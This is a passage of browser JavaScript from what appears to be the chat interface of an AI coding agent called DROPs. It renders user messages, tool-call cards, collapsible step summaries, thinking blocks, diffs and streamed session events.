  waiting.setAttribute('role', 'status');
  waiting.setAttribute('aria-label', 'DROPs is preparing a reply');
  waiting.innerHTML = '<span class="chat-typing-mark" aria-hidden="true"><i></i><i></i><i></i></span>';
  wrap.append(md, waiting);
  return { wrap, md, text: '', prompt, images, tag: null };
}

function applySteerStatus(tag, type) {
  if (type === 'steer-delivered') {
    tag.classList.add('done');
    tag.innerHTML = icon('check', 'xs') + 'Delivered to the agent';
    tag.title = 'The agent received the instruction. Completion is tracked by the active task.';
  } else if (type === 'steer-resend') {
    tag.innerHTML = icon('list', 'xs') + 'Queued for the next turn';
  } else {
    tag.classList.add('done');
    tag.innerHTML = icon('undo', 'xs') + 'Returned to the message box';
  }
}

function showInlineReplyError(v, entry, message, partial = '') {
  responsePaints.delete(entry.md);
  entry.md.classList.remove('is-streaming');
  if (partial) renderMd(entry.md, partial, true, v.data.projectDir);
  const failure = h('div', 'inline-reply-error');
  const status = h('span', '', partial ? `Incomplete reply. ${message}` : message);
  status.setAttribute('role', 'status');
  const retry = h('button', 'ui-text-btn', 'Retry reply');
  retry.type = 'button';
  retry.onclick = () => {
    retry.remove();
    sendInlineReply(v, entry.prompt, entry.images);
  };
  failure.append(status, retry);
  entry.wrap.append(failure);
  if (entry.tag) entry.tag.textContent = 'Reply failed';
  autoScroll(v);
}

function renderSavedInlineReply(v, reply) {
  appendUser(v, reply.prompt, null, reply.images || []);
  const active = !!v.activeInlineIds?.has(reply.replyId);
  const entry = createInlineReply(reply.prompt, reply.images || [], active);
  const { wrap, md } = entry;
  wrap.dataset.inlineId = reply.replyId;
  if (reply.error) showInlineReplyError(v, entry, reply.error, reply.partial);
  else if (reply.text) renderMd(md, reply.text, true, v.data.projectDir);
  else if (active) (v.inlineReplies ||= new Map()).set(reply.replyId, entry);
  else showInlineReplyError(v, entry, 'DROPs closed before this reply finished.', reply.partial);
  place(v, wrap);
}

function noticeEl(ic, text) {
  const n = h('div', 'notice');
  n.innerHTML = `${icon(ic, 'xs')}<span class="notice-txt">${esc(text)}</span>`;
  return n;
}
function upsertNotice(v, key, ic, text) {
  if (!v.coalescedNotices) v.coalescedNotices = new Map();
  const prev = v.coalescedNotices.get(key);
  if (prev && prev.el?.isConnected) {
    prev.count += 1;
    prev.log.push(text);
    prev.el.innerHTML = `${icon(ic, 'xs')}<span class="notice-txt">${esc(`${text} (${prev.count}×)`)}</span>`;
    prev.el.title = prev.log.join('\n');
    return prev.el;
  }
  const el = noticeEl(ic, text);
  el.title = text;
  v.coalescedNotices.set(key, { el, count: 1, log: [text] });
  return place(v, el);
}

function appendUser(v, text, turnIndex, images = [], tag = null) {
  const wrap = h('div', 'msg-user');
  wrap._prompt = { text, images };
  if (images.length) {
    const im = h('div', 'imgs');
    for (const b of images) {
      const i = h('img');
      i.src = `data:${b.source.media_type};base64,${b.source.data}`;
      i.alt = 'Attached image';
      const open = h('button', 'chat-user-image'); open.type = 'button';
      open.setAttribute('aria-label', `View attached image ${im.childElementCount + 1}`);
      open.onclick = () => openImageLightbox(i, open);
      open.appendChild(i); im.appendChild(open);
    }
    wrap.appendChild(im);
  }
  wrap.appendChild(h('div', 'bubble', text));
  if (tag) { const t = h('span', 'tag'); t.innerHTML = icon('zap', 'xs') + esc(tag); wrap.appendChild(t); }
  if (turnIndex != null) addRewind(v, wrap, turnIndex);
  return place(v, wrap);
}
function addRewind(v, wrap, turnIndex) {
  (v.turnPrompts ||= new Map()).set(turnIndex, wrap._prompt);
  const tools = h('div', 'tools');
  const r = h('button', 'btn ghost sm'); r.innerHTML = icon('undo', 'xs') + 'Rewind'; r.title = 'Restore files and conversation to just before this message';
  r.onclick = () => rewind(v, turnIndex);
  const c = h('button', 'btn ghost sm'); c.innerHTML = icon('copy', 'xs'); c.title = 'Copy message';
  c.onclick = async () => {
    try { await navigator.clipboard.writeText($('.bubble', wrap).textContent); toast('Copied'); }
    catch { toast('Could not copy this message.'); }
  };
  tools.append(r, c);
  wrap.prepend(tools);
}

async function copyImageElement(imgEl) {
  if (!imgEl?.src) return false;
  try {
    const canvas = document.createElement('canvas');
    canvas.width = imgEl.naturalWidth || imgEl.width || 1;
    canvas.height = imgEl.naturalHeight || imgEl.height || 1;
    const ctx = canvas.getContext('2d');
    ctx.drawImage(imgEl, 0, 0);
    const blob = await new Promise((resolve) => canvas.toBlob(resolve, 'image/png'));
    if (!blob || typeof ClipboardItem === 'undefined') throw new Error('ClipboardItem unavailable');
    await navigator.clipboard.write([new ClipboardItem({ 'image/png': blob })]);
    toast('Image copied');
    return true;
  } catch {
    try {
      await navigator.clipboard.writeText(imgEl.src);
      toast('Image data URL copied');
      return true;
    } catch {
      toast('Could not copy image');
      return false;
    }
  }
}

function openImageLightbox(imgEl, trigger) {
  const previous = $('.img-lightbox');
  previous?.querySelector('.img-lightbox-close')?.click();
  const box = h('div', 'img-lightbox');
  box.setAttribute('role', 'dialog');
  box.setAttribute('aria-modal', 'true');
  box.setAttribute('aria-label', 'Image preview');
  const full = h('img');
  full.src = imgEl.src;
  full.alt = imgEl.alt || 'Chat image';
  const bar = h('div', 'img-lightbox-bar');
  const copyBtn = h('button', 'btn primary sm');
  copyBtn.type = 'button';
  copyBtn.innerHTML = `${icon('copy', 'xs')} Copy image`;
  copyBtn.onclick = () => copyImageElement(full);
  const closeBtn = h('button', 'btn ghost sm img-lightbox-close');
  closeBtn.type = 'button';
  closeBtn.textContent = 'Close';
  const close = () => { box.remove(); document.removeEventListener('keydown', onEsc, true); release(); };
  const onEsc = (e) => { if (e.key === 'Escape') { e.stopPropagation(); close(); } };
  closeBtn.onclick = close;
  box.onclick = (e) => { if (e.target === box) close(); };
  bar.append(copyBtn, closeBtn);
  box.append(full, bar);
  document.body.appendChild(box);
  const release = trapFocus(box, trigger);
  document.addEventListener('keydown', onEsc, true);
}

// Delegated click handler for images inside assistant markdown/tool outputs + reliable Ctrl+C copy in chat.
document.addEventListener('click', (e) => {
  const img = (/** @type {Element} */ (e.target))?.closest?.('#threads .tool-shots img, #threads .md img');
  if (img && !img.closest('.chat-screenshot-open')) openImageLightbox(img);
});
document.addEventListener('keydown', (e) => {
  if ((e.ctrlKey || e.metaKey) && !e.shiftKey && !e.altKey && e.key.toLowerCase() === 'c') {
    if ((/** @type {Element} */ (e.target))?.closest?.('input, textarea, [contenteditable], .monaco-editor, .xterm')) return;
    const sel = window.getSelection?.()?.toString();
    if (sel) navigator.clipboard?.writeText(sel).catch(() => {});
  }
});

// ---------- step groups ----------
// Tool calls and thinking between two pieces of assistant text collapse into one line such as
// "Read 2 files, edited app.js, ran a command  +12 −3 ›". Click it to see each step. A group opens
// by itself while a step waits for the user (approval or a question) and closes again afterwards.
const STEP_KIND = (n) => (n === 'read_file' ? 'read' : n === 'list_dir' ? 'list' : ['glob', 'grep'].includes(n) ? 'search'
  : ['edit_file', 'multi_edit', 'write_file'].includes(n) ? 'edit' : isShellTool(n) || n === 'start_process' ? 'run'
    : n === 'fetch_url' || n === 'web_fetch' ? 'fetch' : n === 'web_search' ? 'web' : n === 'task' ? 'agent'
      : n === 'browser' ? 'browser' : n === 'app' ? 'app' : n === 'computer' ? 'computer'
        : n === 'check_requirement' ? 'verify' : ['impact', 'find_breaking_change', 'audit'].includes(n) ? 'audit'
          : n === 'skill' ? 'skill' : n === 'schedule' ? 'schedule'
            : n.startsWith('mcp__') ? 'mcp' : n === 'ask_user' ? 'ask' : n === 'remember' ? 'note'
              : n === 'process_output' || n === 'stop_process' ? 'proc' : 'other');
const plural = (n, one, many) => (n === 1 ? one : `${n} ${many}`);
function stepsPhrase(cards, thought) {
  const by = {};
  // Only finished steps are told in the past tense; one waiting for approval has not run yet.
  for (const c of cards) if (!c.classList.contains('waiting') && c.dataset.status !== 'denied') (by[STEP_KIND(c.dataset.name || '')] ||= []).push(c);
  const parts = [];
  if (thought) parts.push(thought);
  const files = (list) => [...new Set(list.map((c) => c.dataset.path || c.dataset.sum).filter(Boolean))];
  if (by.read) { const f = files(by.read); parts.push(f.length === 1 ? `read ${baseName(f[0])}` : `read ${f.length || by.read.length} files`); }
  if (by.list) parts.push(plural(by.list.length, 'listed a folder', 'folders').replace(/^(\d+)/, 'listed $1'));
  if (by.search) parts.push(by.search.length === 1 ? 'searched the code' : `searched the code ${by.search.length} times`);
  if (by.edit) {
    const f = files(by.edit);
    const created = by.edit.every((c) => c.dataset.isNew === '1');
    parts.push(f.length === 1 ? `${created ? 'created' : 'edited'} ${baseName(f[0])}` : `${created ? 'created' : 'edited'} ${f.length || by.edit.length} files`);
  }
  if (by.run) parts.push(plural(by.run.length, 'ran a command', 'commands').replace(/^(\d+)/, 'ran $1'));
  if (by.fetch) parts.push(plural(by.fetch.length, 'fetched a page', 'pages').replace(/^(\d+)/, 'fetched $1'));
  if (by.web) parts.push('searched the web');
  if (by.agent) parts.push(plural(by.agent.length, 'ran a sub-agent', 'sub-agents').replace(/^(\d+)/, 'ran $1'));
  if (by.browser) parts.push(by.browser.length === 1 ? 'checked the browser' : `checked the browser ${by.browser.length} times`);
  if (by.app) parts.push(by.app.length === 1 ? 'checked the app' : `checked the app ${by.app.length} times`);
  if (by.computer) parts.push(by.computer.length === 1 ? 'used the desktop' : `used the desktop ${by.computer.length} times`);
  if (by.verify) parts.push('verified requirements');
  if (by.audit) parts.push('audited the code');
  if (by.skill) parts.push('loaded a skill');
  if (by.schedule) parts.push('updated a schedule');
  if (by.mcp) parts.push(plural(by.mcp.length, 'called an MCP tool', 'MCP tools').replace(/^(\d+)/, 'called $1'));
  if (by.ask) parts.push('asked you a question');
  if (by.note) parts.push('saved a note');
  if (by.proc) parts.push('checked a background process');
  if (by.other) parts.push(plural(by.other.length, 'used a tool', 'tools').replace(/^(\d+)/, 'used $1'));
  const s = parts.join(', ');
  return s ? s[0].toUpperCase() + s.slice(1) : '';
}
function stepsGroup(parent) {
  const el = h('div', 'step-group');
  const head = h('button', 'steps-head');
  head.innerHTML = `<span class="steps-st"></span><span class="steps-sum"></span><span class="steps-now"></span><span class="steps-diff"></span><span class="steps-err"></span>${icon('chevronRight', 'xs steps-chev')}`;
  const body = h('div', 'steps-body');
  el.append(head, body);
  parent.appendChild(el);
  const g = {
    el, body, userToggled: false, autoOpened: false,
    open(on) { el.classList.toggle('open', on); head.setAttribute('aria-expanded', on ? 'true' : 'false'); },
    update() {
      const cards = [...body.querySelectorAll(':scope > .tool')];
      const thinks = [...body.querySelectorAll(':scope > .thinking')];
      const hasNotes = !!body.querySelector(':scope > .step-note:not(:empty)');
      el.hidden = !cards.length && !thinks.length && !hasNotes;
      const running = cards.find((c) => c.classList.contains('running')) || thinks.find((t) => t.classList.contains('is-live'));
      const waiting = cards.some((c) => c.classList.contains('waiting'));
      const lastThink = thinks[thinks.length - 1];
      const secs = thinks.reduce((n, t) => n + Number(t.dataset.secs || 0), 0);
      const thought = !thinks.length ? '' : lastThink.dataset.heading ? lastThink.dataset.heading.replace(/^./, (c) => c.toLowerCase()) : secs ? `thought for ${secs}s` : 'thought';
      const phrase = stepsPhrase(cards, thought);
      const waitFor = cards.some((c) => c.classList.contains('waiting') && c.dataset.name !== 'ask_user') ? 'approval' : 'answer';
      $('.steps-sum', head).textContent = waiting ? (phrase ? `${phrase} · waiting for your ${waitFor}` : `Waiting for your ${waitFor}`) : phrase || (cards.length || hasNotes ? 'Activity' : 'Thinking');
      const now = running?.classList.contains('tool') ? `${toolInfo(running.dataset.name)[0]} ${running.dataset.sum || ''}`.trim() : '';
      $('.steps-now', head).textContent = now ? (now.length > 60 ? now.slice(0, 60) + '…' : now) + '…' : '';
      const add = cards.reduce((n, c) => n + Number(c.dataset.added || 0), 0), del = cards.reduce((n, c) => n + Number(c.dataset.removed || 0), 0);
      $('.steps-diff', head).innerHTML = add || del ? `<span class="a">+${add}</span><span class="d">−${del}</span>` : '';
      const failed = cards.filter((c) => c.classList.contains('error') && !c.classList.contains('recovered') && c.dataset.status !== 'denied').length;
      const blocked = cards.filter((c) => c.dataset.status === 'denied').length;
      const recovered = cards.filter((c) => c.classList.contains('recovered')).length;
      $('.steps-err', head).textContent = [failed && `${failed} failed`, blocked && `${blocked} blocked`, recovered && `${recovered} recovered`].filter(Boolean).join(' · ');
      $('.steps-st', head).className = 'steps-st' + (running ? ' running' : waiting ? ' waiting' : '');
      el.classList.toggle('waiting', waiting);
      if (waiting && !el.classList.contains('open')) { g.autoOpened = true; g.open(true); }
      else if (!waiting && g.autoOpened && !g.userToggled) { g.autoOpened = false; g.open(false); }
    },
  };
  head.onclick = () => { g.userToggled = true; g.autoOpened = false; g.open(!el.classList.contains('open')); };
  el._g = g;
  let queued = false;
  new MutationObserver(() => {
    if (queued) return;
    queued = true;
    requestAnimationFrame(() => { queued = false; g.update(); });
  }).observe(body, { childList: true, subtree: true, attributes: true, attributeFilter: ['class', 'data-sum', 'data-added', 'data-status'] });
  g.open(false);
  return g;
}
// Where the next step goes: the step group at the end of `parent`, or a new one after its text.
function stepsHost(parent) {
  const last = parent.lastElementChild;
  return (last?.classList.contains('step-group') ? last._g : stepsGroup(parent)).body;
}

function isActivityBlock(type, name) {
  return type === 'tool_use' && name !== 'wrap_up' && name !== 'mark_chapter';
}

function putNarrationInActivity(v, group) {
  if (v.progressHost?.closest('.assistant') === group) return;
  const textBlocks = [...v.blocks.values()].filter((block) => block.type === 'text' && block.el.parentElement === group);
  const previous = textBlocks[0]?.el.previousElementSibling;
  const last = group.lastElementChild;
  v.progressHost = last?.classList.contains('step-group') ? last._g.body
    : previous?.classList.contains('step-group') ? previous._g.body : stepsHost(group);
  for (const { el } of textBlocks) {
    el.classList.replace('chat-answer', 'step-note');
    v.progressHost.appendChild(el);
  }
}

// Thinking models write headings like "**Verifying the syntax**". The newest one is the best
// one-line description of what the agent is doing, so the step line shows it.
function thinkingHeading(text) {
  const all = [...String(text || '').matchAll(/^\s*\*\*(.{3,80}?)\*\*\s*$/gm)];
  return all.length ? all[all.length - 1][1].trim() : '';
}
function setThinkInfo(el, text, secs) {
  const head = thinkingHeading(text);
  el.dataset.heading = head;
  if (secs != null) el.dataset.secs = String(secs);
  const t = $('.think-title', el);
  if (t) t.textContent = head || (el.classList.contains('is-live') ? 'Thinking…' : 'Thought');
  const meta = $('.think-meta', el);
  if (meta) meta.textContent = secs != null ? `${secs}s` : (() => { const w = countWords(text); return w ? `${w} words` : ''; })();
}
function thinkingEl(text, live) {
  const d = h('details', 'thinking' + (live ? ' is-live' : ''));
  const s = h('summary');
  s.innerHTML = `${icon('chevronRight', 'xs caret')}<span class="think-title"></span><span class="think-meta"></span>`;
  s.addEventListener('click', () => { d.dataset.userToggled = '1'; });
  const body = h('div', 'think-body', text);
  d.append(s, body);
  setThinkInfo(d, text, null);
  return d;
}

function toolCard(v, id, name, parent) {
  const [verb, ic] = toolInfo(name);
  const el = h('div', 'tool');
  const head = h('div', 'tool-head');
  head.innerHTML = `<span class="ti">${icon(ic, 'sm')}</span><button type="button" class="tool-verb" aria-expanded="false">${esc(verb)}</button><span class="tool-sum"></span><span class="tool-meta"></span><span class="tool-acts"></span><span class="tool-time"></span><span class="st running"></span>`;
  const body = h('div', 'tool-body');
  const toggle = $('.tool-verb', head);
  const collapse = (on) => {
    el.classList.toggle('collapsed', on);
    toggle.setAttribute('aria-expanded', String(!on));
  };
  el.append(head, body);
  head.onclick = (e) => {
    const button = (/** @type {Element} */ (e.target)).closest('button');
    if (!button || button === toggle) collapse(!el.classList.contains('collapsed'));
  };
  el.dataset.name = name;
  el.classList.add('collapsed');
  (parent ? stepsHost(parent) : v.el).appendChild(el);
  let out = null, raw = '', steps = null, file = null, outputNode = null, outputScroll = 0, inputSize = 0;
  let outputFrame = 0, pendingOutput = '';
  const scrollOutput = () => {
    if (outputScroll || el.classList.contains('collapsed') || v.el.hidden) return;
    outputScroll = requestAnimationFrame(() => {
      outputScroll = 0;
      if (body.offsetParent) body.scrollTop = body.scrollHeight;
    });
  };
  const discardPendingOutput = () => {
    if (outputFrame) cancelAnimationFrame(outputFrame);
    outputFrame = 0;
    pendingOutput = '';
  };
  const paintOutput = () => {
    outputFrame = 0;
    if (!el.isConnected || !pendingOutput) {
      pendingOutput = '';
      return;
    }
    if (!out) { out = h('pre', 'tool-out'); body.appendChild(out); }
    out.className = 'tool-out';
    if (!outputNode) {
      outputNode = document.createTextNode(out.textContent);
      out.replaceChildren(outputNode);
    }
    outputNode.appendData(pendingOutput);
    pendingOutput = '';
    if (outputNode.length > 60000) outputNode.deleteData(0, outputNode.length - 50000);
    scrollOutput();
    autoScroll(v);
  };
  // Elapsed time while a tool runs (shown from 2 s), kept after it ends when it took a while.
  let t0 = 0, timer = null;
  const timeEl = $('.tool-time', head);
  const fmt = (ms) => { const sec = Math.round(ms / 1000); return sec < 60 ? sec + 's' : Math.floor(sec / 60) + 'm ' + String(sec % 60).padStart(2, '0') + 's'; };
  const tickTime = (on) => {
    if (on && !timer) { t0 = t0 || Date.now(); timer = setInterval(() => { const ms = Date.now() - t0; if (ms >= 2000) timeEl.textContent = fmt(ms); }, 1000); }
    if (!on && timer) { clearInterval(timer); timer = null; const ms = Date.now() - t0; timeEl.textContent = ms >= 2000 ? fmt(ms) : ''; }
  };
  const meta = $('.tool-meta', head), acts = $('.tool-acts', head);
  const copyBtn = h('button'); copyBtn.innerHTML = icon('copy', 'xs'); copyBtn.title = 'Copy output';
  copyBtn.onclick = () => {
    const txt = (body.innerText || body.textContent || '').trim() || $('.tool-sum', head).textContent;
    if (!txt) return;
    navigator.clipboard.writeText(txt);
    toast('Copied tool output');
  };
  acts.appendChild(copyBtn);
  const c = {
    el, name, body,
    setDuration: (ms) => { if (Number.isFinite(ms) && ms >= 2000) timeEl.textContent = fmt(ms); },
    setSummary: (s) => { const t = $('.tool-sum', head); t.textContent = s || ''; t.title = s || ''; el.dataset.sum = s || ''; },
    setStatus: (s) => {
      if (s === 'done' || s === 'error' || s === 'denied') discardPendingOutput();
      tickTime(s === 'running' || s === 'composing');
      const status = { error: 'failed', denied: 'blocked', done: 'completed', composing: 'preparing' }[s] || s;
      toggle.setAttribute('aria-label', `${verb}, ${status}`);
      const st = $('.st', head);
      st.className = 'st ' + (s === 'composing' ? 'running' : s);
      st.innerHTML = s === 'done' ? icon('check', 'xs') : s === 'error' || s === 'denied' ? icon('x', 'xs') : s === 'waiting' ? icon('clock', 'xs') : '';
      el.classList.toggle('running', s === 'running' || s === 'composing');
      el.classList.toggle('done', s === 'done');
      el.dataset.status = s;
      el.classList.toggle('error', s === 'error' || s === 'denied');
      el.classList.toggle('waiting', s === 'waiting');
    },
    collapse,
    setImages: (imgs) => {
      el.querySelector('.tool-shots')?.remove();
      if (!imgs?.length) return;
      const box = h('div', 'tool-shots');
      for (const b of imgs.slice(-2)) {
        const i = h('img'); i.src = `data:${b.source.media_type};base64,${b.source.data}`; i.alt = 'Screenshot'; i.loading = 'lazy';
        i.title = 'Click to enlarge';
        i.onclick = (e) => { e.stopPropagation(); box.classList.toggle('zoom'); };
        box.appendChild(i);
      }
      head.after(box);
    },
    setCommand: (cmd) => { body.querySelector('.cmd')?.remove(); const p = h('pre', 'tool-out cmd', cmd); body.prepend(p); },
    liveInput: (chunk) => {
      inputSize += chunk.length;
      raw = (raw + chunk).slice(-2400);
      if (!out) { out = h('pre', 'tool-out live'); body.appendChild(out); }
      out.textContent = inputSize > raw.length ? '…' + raw : raw;
      meta.textContent = inputSize > 300 ? `${(inputSize / 1024).toFixed(1)} KB` : '';
      scrollOutput();
    },
    clearLive: () => { discardPendingOutput(); out?.remove(); out = outputNode = null; raw = ''; inputSize = 0; meta.textContent = ''; },
    setOutput: (text) => { discardPendingOutput(); if (!out) { out = h('pre', 'tool-out'); body.appendChild(out); } out.className = 'tool-out'; out.textContent = text; outputNode = null; },
    appendOutput: (chunk) => {
      pendingOutput = (pendingOutput + chunk).slice(-60000);
      if (!outputFrame) outputFrame = requestAnimationFrame(paintOutput);
    },
    setDiff: (diff) => {
      body.querySelector('.diff')?.remove();
      body.prepend(renderDiff(diff));
      meta.innerHTML = `${diff.isNew ? '<span>new</span>' : ''}<span class="a">+${Number(diff.added) || 0}</span><span class="d">−${Number(diff.removed) || 0}</span>`;
      file = diff.path;
      Object.assign(el.dataset, { path: diff.path || '', isNew: diff.isNew ? '1' : '', added: String(diff.added || 0), removed: String(diff.removed || 0) });
      if (file && !acts.querySelector('[data-file-act]') && S.project) {
        const o = h('button'); o.dataset.fileAct = '1'; o.innerHTML = icon('external', 'xs'); o.title = 'Open file'; o.onclick = () => Editor.openFile(file);
        const r = h('button'); r.dataset.fileAct = '1'; r.innerHTML = icon('diff', 'xs'); r.title = 'Review all session changes to this file'; r.onclick = () => Editor.openSessionDiff(file);
        acts.prepend(r, o);
      }
    },
    setSources: (list) => {
      body.querySelector('.sources')?.remove();
      const s = h('div', 'sources');
      for (const r of list) {
        let safeHref = '';
        try { const u = new URL(String(r?.url || '')); if (u.protocol === 'http:' || u.protocol === 'https:') safeHref = u.href; } catch { /* ignore */ }
        if (safeHref) { const a = h('a', '', r.title || safeHref); a.href = safeHref; a.target = '_blank'; a.rel = 'noopener noreferrer'; a.title = safeHref; s.appendChild(a); }
        else { s.appendChild(h('span', '', String(r?.title || r?.url || ''))); }
      }
      body.appendChild(s);
    },
    addStep: (line) => {
      if (!steps) { steps = h('ul', 'steps'); body.prepend(steps); }
      steps.appendChild(h('li', '', line));
      meta.textContent = `${steps.childElementCount} steps`;
      body.scrollTop = body.scrollHeight;
    },
    setReport: (text) => { body.querySelector('.report')?.remove(); const r = h('div', 'report md'); renderMd(r, text, true, v.data.projectDir); body.appendChild(r); },
  };
  v.tools.set(id, c);
  return c;
}

function renderDiff(diff) {
  const d = h('div', 'diff');
  for (const hk of diff.hunks) {
    d.appendChild(h('div', 'hh', hk.header));
    for (const l of hk.lines) {
      const row = h('div', 'ln' + (l.t === '+' ? ' a' : l.t === '-' ? ' d' : ''));
      row.innerHTML = `<span class="no">${esc(l.o ?? '')}</span><span class="no">${esc(l.n ?? '')}</span><span class="sg">${l.t === ' ' ? '' : l.t === '-' ? '−' : '+'}</span><span>${esc(l.s)}</span>`;
      d.appendChild(row);
    }
  }
  if (diff.truncated) d.appendChild(h('div', 'more', '… diff truncated — open the review to see everything'));
  if (!diff.hunks.length) d.appendChild(h('div', 'more', 'No changes'));
  return d;
}

// ---------- live events ----------
function onEvent(ev) {
  const v = S.views.get(ev.sessionId);
  if (!v) { if (ev.type === 'status' || ev.type === 'done' || ev.type === 'session-title') Panels.renderSessions(); return; }
  const cur = S.current === v.id;
  switch (ev.type) {
    case 'turn-start': {
      v.activity = [];
      v.activityTurnIndex = ev.turnIndex;
      v.proof = [];
      if (cur) { Panels.renderToolActivity(); Panels.renderProof(true); Panels.renderProblemEvidence(); renderVerificationStatus(v); }
      v.browserAction = null;
      v.turnVerification = null;
      v.turnChangedPaths = new Set();
      v.turnSources = [];
      v.turnAnswerElements = [];
      v.turnScreenshots = [];
      v.group = null;
      v._docCards = new Map();
      v.lastTurnIndex = ev.turnIndex;
      v.lastModelRequest = null;
      v.turnStartedAt = Date.now();
      v.turnEndedAt = null;
      const u = v.el.querySelector('.msg-user.pending');
      if (u) { u.classList.remove('pending'); u.querySelector('.tag')?.remove(); addRewind(v, u, ev.turnIndex); }
      v.data.title = ev.title;
      if (cur) $('#sessionTitle').textContent = ev.title;
      v.el.querySelector('.plan-cta')?.remove();
      Panels.renderSessions();
      if (cur) Panels.renderStatus();
      break;
    }
    case 'session-title':
      v.data.title = ev.title;
      if (cur) $('#sessionTitle').textContent = ev.title;
      Panels.renderSessions();
      break;
    case 'status':
      v.busy = ev.busy;
      setWorking(v, ev.busy);
      if (ev.busy) { v.lastAborted = false; v.lastError = false; v.turnStartCost = v.data.usage.cost; v.turnStartOut = v.data.usage.output || 0; }
      if (cur) { updateComposer(); Panels.renderStatus(); Panels.renderPlan(); renderMissionBar(v); }
      Panels.markSession(v);
      Panels.renderTasks?.({ badgeOnly: true });
      if (S.lens === 'mission') Panels.renderMissionDeck?.();
      break;
    case 'task-started':
    case 'task-queued':
    case 'task-ended':
    case 'task-cancelled':
    case 'task-event': {
      // A message that waited in the queue: when it starts, it moves below the previous answer;
      // if it is cancelled, it says so.
      const u = ev.task_id && v.el.querySelector(`.msg-user[data-task="${CSS.escape(ev.task_id)}"]`);
      if (u && (ev.type === 'task-started' || ev.type === 'task-cancelled')) u.querySelector('.send-now')?.remove();
      if (u && ev.type === 'task-started') {
        u.querySelector('.tag')?.remove();
        u.classList.add('pending'); // its turn-start adds the Rewind button
        v.group = null;
        place(v, u);
      } else if (u && ev.type === 'task-cancelled') {
        const t = u.querySelector('.tag');
        if (t) t.innerHTML = icon('x', 'xs') + 'Cancelled — not sent';
      } else if (u && ev.type === 'task-ended' && ev.status === 'failed') {
        const tag = u.querySelector('.tag');
        if (tag && !tag.classList.contains('done')) {
          tag.setAttribute('role', 'status');
          tag.textContent = 'Failed to complete';
          tag.title = ev.error || '';
        }
      }
      if (ev.type === 'task-ended' && (ev.isBackground || v.data?.isBackground) && S.current !== ev.sessionId) {
        showBgDoneCard(ev);
      }
      Panels.renderTasks?.();
      if (cur) renderQueue();
      break;
    }
    case 'agent-split':
      Panels.renderSessions?.();
      Panels.renderTasks?.();
      break;
    case 'iteration-start':
      if (!v.group || !v.group.isConnected) v.group = makeAssistantGroup(v, true);
      v.blocks.clear();
      v.progressHost = null;
      setWorking(v, true, 'Thinking');
      break;
    case 'block-start': {
      const g = v.group || makeAssistantGroup(v, true);
      const rec = { type: ev.blockType, text: '' };
      if (ev.blockType === 'server_tool_use' || isActivityBlock(ev.blockType, ev.name)) putNarrationInActivity(v, g);
      if (ev.blockType === 'text') {
        const activity = v.progressHost?.closest('.assistant') === g ? v.progressHost : null;
        rec.el = h('div', `md is-streaming ${activity ? 'step-note' : 'chat-answer'}`);
        v.turnAnswerElements?.push(rec.el);
        (activity || g).appendChild(rec.el);
        paintResponse(v, rec.el, '', false);
        setWorking(v, true, 'Writing');
      }
      else if (ev.blockType === 'thinking') { rec.el = thinkingEl('', true); rec.started = Date.now(); stepsHost(g).appendChild(rec.el); setWorking(v, true, 'Thinking'); }
      else if (ev.blockType === 'tool_use') {
        if (isActivityBlock(ev.blockType, ev.name) && ev.name !== 'todo_write') {
          rec.card = toolCard(v, ev.id, ev.name, g);
          rec.card.setStatus('composing'); rec.card.setSummary('');
        }
        setWorking(v, true, toolInfo(ev.name)[0]);
      } else if (ev.blockType === 'server_tool_use') {
        rec.card = toolCard(v, ev.id, ev.name, g); rec.card.setStatus('running'); rec.card.collapse(true);
        v.lastWeb = rec.card;
        setWorking(v, true, ev.name === 'web_search' ? 'Searching the web' : 'Fetching');
      } else if (ev.blockType === 'web_search_tool_result') {
        v.progressHost = null;
        if (v.lastWeb) { v.lastWeb.setStatus('done'); if (ev.results) v.lastWeb.setSources(ev.results); }
        if (Array.isArray(ev.results)) v.turnSources?.push(...ev.results);
      } else if (ev.blockType === 'web_fetch_tool_result') {
        v.progressHost = null;
        v.lastWeb?.setStatus('done');
      }
      v.blocks.set(ev.index, rec);
      autoScroll(v);
      break;
    }
    case 'text-delta': {
      const r = v.blocks.get(ev.index); if (!r) break;
      r.text += ev.text;
      paintResponse(v, r.el, r.text);
      break;
    }
    case 'thinking-delta': {
      const r = v.blocks.get(ev.index); if (!r) break;
      r.text += ev.text;
      if (!r.pending) {
        r.pending = true;
        requestAnimationFrame(() => {
          r.pending = false;
          const body = $('.think-body', r.el);
          if (body) { body.textContent = r.text; body.scrollTop = body.scrollHeight; }
          const now = performance.now();
          if (!r.infoAt || now - r.infoAt >= 200) {
            r.infoAt = now;
            setThinkInfo(r.el, r.text, Math.round((Date.now() - (r.started || Date.now())) / 1000));
          }
          autoScroll(v);
        });
      }
      break;
    }
    case 'input-delta': { const r = v.blocks.get(ev.index); if (!r) break; r.text += ev.partial; if (r.card && r.type === 'tool_use') r.card.liveInput(ev.partial); break; }
    case 'block-stop': {
      const r = v.blocks.get(ev.index); if (!r) break;
      if (r.type === 'text') paintResponse(v, r.el, r.text, true);
      else if (r.type === 'thinking') {
        r.el.classList.remove('is-live');
        setThinkInfo(r.el, r.text, Math.round((Date.now() - (r.started || Date.now())) / 1000));
        if (!r.el.dataset.userToggled) r.el.open = false;
        if (!r.text.trim()) r.el.remove();
      }
      else if (r.type === 'server_tool_use' && r.card) { try { const inp = JSON.parse(r.text || '{}'); r.card.setSummary(inp.query || inp.url || ''); } catch { /* partial */ } }
      else if (r.type === 'tool_use') v.progressHost = null;
      setWorking(v, true, 'Working');
      break;
    }
    case 'tool-start': {
      if (ev.name === 'todo_write' || ev.name === 'wrap_up' || ev.name === 'mark_chapter') break;
      if (ev.name === 'browser') {
        beginBrowserAction(v, ev);
        if (cur) renderBrowserActivity(v);
      }
      let c = v.tools.get(ev.id);
      if (!c) c = toolCard(v, ev.id, ev.name, v.group);
      c.clearLive();
      c.setSummary(ev.summary || summarize(ev.name, ev.input));
      c.setStatus('running');
      if (isShellTool(ev.name) || ev.name === 'start_process') c.setCommand(ev.input.command);
      if (ev.mcp) c.setCommand(JSON.stringify(ev.input));
      if (ev.diff) c.setDiff(ev.diff);
      {
        const rawPath = ev.input?.path || ev.input?.file || ev.diff?.path;
        if (rawPath && typeof rawPath === 'string' && ev.name !== 'list_dir' && ev.name !== 'glob') {
          const root = (S.project || '').replace(/\\/g, '/').replace(/\/+$/, '');
          let rel = rawPath.replace(/\\/g, '/').replace(/^\.\//, '').replace(/\/+$/, '');
          if (root && rel.toLowerCase().startsWith(root.toLowerCase() + '/')) rel = rel.slice(root.length + 1);
          if (rel && rel !== '.') {
            v.activeFiles = v.activeFiles || new Map();
            v.recentFiles = v.recentFiles || new Map();
